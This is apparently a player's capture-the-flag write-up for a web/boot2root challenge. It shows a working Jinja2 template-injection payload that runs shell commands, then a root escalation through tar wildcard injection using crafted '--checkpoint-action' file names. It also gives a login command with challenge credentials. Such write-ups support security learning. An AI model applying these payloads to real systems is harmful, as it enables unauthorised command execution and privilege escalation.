# OP REDNOSE 7: Rootolphs sidste kanetur — writeup

| | |
| --- | --- |
| CTF | NC3CTF 2026 |
| CTFd id | 35 |
| Category | OP REDNOSE — OSINT / Web (tag medium,web,boot2root) |
| Difficulty | medium |
| Points | 1000 (dynamic) |
| Flag | `NC3{rootolph_the_rootless_reindeer}` |

Uses the same Flight Ops instance as OP REDNOSE 6 (id 34), so one instance covers both. The
flag lives in `/root/flag.txt` on the panel host, so the route is: panel login → template
injection → `www-data` shell → one `sudo` command as root.

## Step 1: Jinja2 SSTI in the preview

`POST /preview` with the form field `draft` renders the text as a Jinja2 template, so
`{{ 7*7 }}` comes back as `49`. The workshop fields (`recipient_name` and friends) are
substituted the same way. Command execution through the usual Jinja global:

```
{{ lipsum.__globals__.os.popen('id').read() }}
```

returns `uid=33(www-data)`. The response echoes the draft into the textarea **and** renders
the preview, so take the **last** `<div class="rendered-message">` match, not the first.

Driver: `tools/go/panel`/main.go`, built to `bin/panel`.

```bash
./bin/panel -host op-rednose-6-nisser-uden-graense-<hash>-ctf.challs.challenges-nc3ctf.dk \
            -user operator -pass 'Yolka!Sneg!2412' -cmd 'id'
```

It logs in with a cookie jar, posts the payload as `draft`, and prints the rendered preview
after unescaping entities. The credentials come from the archived Openfire chat in challenge
34 (`challenges/6_Nisser_uden_grænser/writeup.md`).

## Step 2: root through the campaign archive

`sudo -l` as `www-data` allows exactly one command:

```
(root) NOPASSWD: /usr/local/bin/archive-campaigns
```

and that script is a wildcard-injection classic:

```sh
#!/bin/sh
set -eu
cd /srv/campaigns
tar -czf /var/backups/campaigns.tar.gz *
```

`/srv/campaigns` is owned by `www-data`, so two file names there become two tar options. tar
runs the checkpoint action through `/bin/sh -c` in that directory, as root, and its stdout
comes back over the same HTTP request:

```bash
cd /srv/campaigns
echo 'cat /root/flag.txt' > shell.sh
touch -- '--checkpoint-action=exec=sh shell.sh'
: > --checkpoint=1
sudo -n /usr/local/bin/archive-campaigns
```

`/root/flag.txt` answers with a Danish debrief and the flag line
`NC3{rootolph_the_rootless_reindeer}`.

## Two details that cost time

- **The exec value must not contain a slash.** A file name with a slash needs a matching
  directory, so `--checkpoint-action=exec=/tmp/sh` silently creates only a file called `--`.
  Put the script in `/srv/campaigns` and use `exec=sh shell.sh`.
- **Clean stray files out of `/srv/campaigns` first.** Leftovers such as `--x=1` make tar
  fail with `option '--x=1' is ambiguous; possibilities: '--xattrs' ...`.

## Environment

The whole box is Debian 13 with the Flask app in `/app` (`panel.py`, `panel_data.py`,
`panel_flag.txt`, `templates/`), served by waitress.

## Artifacts

- Notes: `challenges/7_Rootolphs_sidste_kanetur/notes.md`
- Driver: `tools/go/panel`/main.go` → `bin/panel`
- Companion: `challenges/6_Nisser_uden_grænser/writeup.md` for the credentials and the image
  forensics
